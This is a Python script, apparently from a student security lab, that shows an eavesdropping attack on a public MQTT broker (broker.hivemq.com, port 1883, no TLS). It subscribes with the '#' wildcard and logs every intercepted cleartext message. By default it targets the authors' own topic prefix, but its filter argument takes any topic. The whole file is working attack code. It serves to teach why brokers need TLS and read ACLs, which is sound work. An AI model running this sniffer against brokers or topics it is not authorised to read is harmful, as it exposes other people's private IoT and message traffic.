"""Ataque à Confidencialidade — Eavesdropping via Wildcard (#) em texto claro.

Demonstra que, em um broker MQTT público sem TLS (porta 1883) e sem ACLs de leitura,
um agente atacante pode subscrever o prefixo com wildcard `#` e interceptar todas as
mensagens trafegadas em texto claro sem o conhecimento do Publisher ou do Subscriber.
"""

from datetime import datetime, timezone
import argparse
import sys
import uuid

import paho.mqtt.client as mqtt

BROKER = "broker.hivemq.com"
PORTA = 1883
TOPICO_WILDCARD = "inteli/m8/s7/dupla-debora-mariana/#"


def agora_iso() -> str:
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


def main() -> None:
    parser = argparse.ArgumentParser(description="Ataque MQTT à Confidencialidade (Eavesdropping #)")
    parser.add_argument("--broker", default=BROKER, help="Endereço do broker MQTT")
    parser.add_argument("--porta", type=int, default=PORTA, help="Porta TCP do broker (sem TLS)")
    parser.add_argument("--filtro", default=TOPICO_WILDCARD, help="Filtro wildcard para espionagem")
    parser.add_argument(
        "--client-id",
        default=f"atk-sniffer-{uuid.uuid4().hex[:6]}",
        help="Client ID do agente atacante",
    )
    parser.add_argument(
        "--duracao",
        type=int,
        default=0,
        help="Tempo máximo em segundos (0 = executa continuamente até Ctrl+C)",
    )
    args = parser.parse_args()

    capturadas = 0

    def ao_conectar(client, userdata, flags, reason_code, properties=None):
        print(
            f"[{agora_iso()}] [ATACANTE-CONF] Conectado a {args.broker}:{args.porta} (TCP texto claro) "
            f"| reason_code={reason_code} | client_id={args.client_id}",
            flush=True,
        )
        client.subscribe(args.filtro, qos=0)
        print(
            f"[{agora_iso()}] [ATACANTE-CONF] Subscrição wildcard ativa em: {args.filtro}",
            flush=True,
        )

    def ao_interceptar(client, userdata, msg):
        nonlocal capturadas
        capturadas += 1
        payload = msg.payload.decode("utf-8", errors="replace")
        print(
            f"[{agora_iso()}] [INTERCEPTADO #{capturadas}] tópico={msg.topic} "
            f"| bytes={len(msg.payload)} | texto_claro={payload}",
            flush=True,
        )

    atacante = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id=args.client_id)
    atacante.on_connect = ao_conectar
    atacante.on_message = ao_interceptar
    atacante.connect(args.broker, args.porta, keepalive=60)

    if args.duracao > 0:
        import time

        atacante.loop_start()
        time.sleep(args.duracao)
        atacante.loop_stop()
        atacante.disconnect()
        print(
            f"[{agora_iso()}] [ATACANTE-CONF] Sessão encerrada. Total interceptado: {capturadas} mensagem(ns).",
            flush=True,
        )
    else:
        try:
            atacante.loop_forever()
        except KeyboardInterrupt:
            print(
                f"\n[{agora_iso()}] [ATACANTE-CONF] Encerrado. Total interceptado: {capturadas} mensagem(ns).",
                flush=True,
            )
            atacante.disconnect()
            sys.exit(0)


if __name__ == "__main__":
    main()
